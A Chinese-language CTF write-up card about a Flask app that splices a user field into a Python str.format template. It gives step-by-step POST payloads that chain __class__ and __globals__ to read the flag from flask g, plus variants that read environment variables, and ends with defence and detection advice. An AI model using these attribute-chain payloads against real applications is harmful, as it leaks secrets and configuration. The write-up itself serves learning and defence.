---
id: ctf-web-python-str-format-field-attribute-chain-flask-g-flag
title: Python str.format 把 field 拼成 {1.<field>} 属性链：从 SQLAlchemy User 对象 __globals__ 跳到 flask g.flag
type: scenario
domain: ctf
path: ctf/web
technique: python-str-format-field-attribute-chain-flask-g-flag
tags:
- ctf
- web
- python
- flask
- format-string
- attribute-traversal
- globals
- sqlalchemy
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:33:32+08:00'
  notes: 已对照原文 views.py 与截图核对 field 属性链逐层到 g.flag 一致；卡内未含题面模板前缀与 flag 字面量；dedup 仅命中自身；未实机复现
url: /docs/ctf/web/ctf-web-python-str-format-field-attribute-chain-flask-g-flag/
draft: false
kb_aliases:
- str.format 属性链
- format 字段注入 flask
- __globals__ 属性链 读 g.flag
- field 拼进 format 模板
- Python 格式化字符串 对象穿越
---

## 一句话结论

`getflag` 把用户提交的 `field` 直接拼进 `str.format` 的字段路径：`jdata = '{{"{0}":' + '"{1.' + field + '}", "hash": "{2}"}}'`，再 `jdata.format(field, g.u, mhash)`——`{1.<field>}` 会从第 1 个参数（当前用户的 SQLAlchemy `User` 对象）按属性/下标求值。把 `field` 依次设为 `__class__`、`__class__.save.__globals__`…最终用 `__class__.save.__globals__[db].__class__.__init__.__globals__[current_app].before_request.__globals__[g].flag` 一路 `__globals__` 走到 flask 的 `g.flag` 读出 flag。

## 原理

- Python `str.format` 字段语法除名字外还支持 `.attr` 与 `[key]` 链：模板 `"{1." + field + "}"` 中 `field` 被原样拼进格式串，攻击者控制了从第 1 个位置参数出发的属性/下标链（`{1.xxx}`，这里第 1 个参数 `g.u` 是 `app.models.User` 实例）。
- 对象图行走：
  1. `__class__` → `<class 'app.models.User'>`（FLASK-SQLAlchemy / flask_sqlalchemy model）。
  2. `.save.__globals__` → `User.save` 定义所在模块的 globals，实测字典含 `'User'`、`'db': <SQLAlchemy engine=sqlite:////tmp/test.db>`、`'current_app': <LocalProxy unbound>` 等。
  3. `[db].__class__.__init__.__globals__` → 进入 `flask_sqlalchemy` 模块 globals：有 `current_app`（`<LocalProxy>`）等。
  4. `[current_app].before_request.__globals__` → `before_request` 装饰器定义所在模块（views）的 globals：有 `g`（`<flask.g of 'app'>`）。
  5. `[g].flag` → 读 flask `g` 上 `before_request` 里写下的 `g.flag = '<flag>'`。
- `field` 同时作为 `{0}` 被替换为 JSON 的键名，响应会回显 `{"<field>": "<表达式结果>", "hash": "..."}`，因此每走一步都能看到对象 repr（报错也是 attr 提示）；`hash` 列为 `sha256('...{0.` + field + `}')` 并不能阻止。
- 与 SSTI 的差别：这里不是模板渲染（无 `{{7*7}}` 求值），而是 `str.format` 的 **getattr/getitem 求值**——不能调用函数，但靠 `__globals__`/`__init__` 跨模块走已足够。

## 触发条件

- Python 服务把用户可控字符串（field/key）拼进 `str.format` 模板的字段部分（`{0.`+x+`}`）。
- 被格式化的参数是应用对象（ORM model 实例 / 模块对象 / 代理），可沿 `__class__`→`save` 方法 `__globals__` 等走到含敏感数据（flag/secret）的模块或上下文。
- 请求上下文里存在目标数据（本例 `before_request` 把 flag 放进 `g.flag`）。

## 利用步骤

1. `POST /getflag  field=__class__` → 回显 `<class 'app.models.User'>`。
2. `field=__class__.save.__globals__` → 回显 globals 字典（看到 `db`、`current_app`、`__builtins__` 等）。
3. `field=__class__.save.__globals__[db].__class__.__init__.__globals__` → 回显 `flask_sqlalchemy` 模块 globals（含 `current_app`）。
4. `field=__class__.save.__globals__[db].__class__.__init__.__globals__[current_app].before_request.__globals__` → 回显含 `'g': <flask.g of 'app'>` 的字典。
5. `field=__class__.save.__globals__[db].__class__.__init__.__globals__[current_app].before_request.__globals__[g].flag` → 回显 flag。

## PoC

```text
POST /getflag  field=__class__
POST /getflag  field=__class__.save.__globals__
POST /getflag  field=__class__.save.__globals__[db].__class__.__init__.__globals__
POST /getflag  field=__class__.save.__globals__[db].__class__.__init__.__globals__[current_app].before_request.__globals__
POST /getflag  field=__class__.save.__globals__[db].__class__.__init__.__globals__[current_app].before_request.__globals__[g].flag
# => {"...__globals__[g].flag": "<flag>", "hash": "<sha256>"}
```

## 变体与关联

- 关联：[[web-python-ssti-redis-prompt-cache-poison-format-globals]]（str.format 求值 `__globals__` 读 FLAG）、[[web-python-ssti-str-format-double-format-dict-leak-flask-secret]]（双 format 泄露字典拿去签 session）、[[web-python-deserialization-django-format-injection-secret-key-pickle-session-rce]]（Django format 注入）。
- 变体：`{0.__class__.__mro__[1].__subclasses__()}`（无 `__globals__` 时找子类）；`[__init__.__globals__]` 取代 `.save`；`"{0.__init__.__globals__[os].environ}"` 读环境变量；`string.Formatter().vformat` / `format_map` 同理。
- 边界：`field` 只接受白名单列名/正则 `^\w+$` 时失效；`str.format` 只能属性/下标不能调函数；对象若被自定义 `__getattr__` 拦截/不暴露 `__globals__` 则走不通。

## 检测与防御

- 防御：不要拼接用户输入进格式串——用 `%`/f-string 常量或映射白名单（`{'username': ..., 'email': ...}[field]`）；控制字段名正则 `^[a-z_]+$` 且不含 `.`/`[`/`]`；不把 flag 放进 `g`/模块全局。
- 检测：请求参数包含 `__class__`、`__globals__`、`__init__`、`__mro__`、`subclasses` 等 dunder 片段；WAF 规则；代码审计 `"...{0." + user_input`、`format(user_input)` 拼接调用。
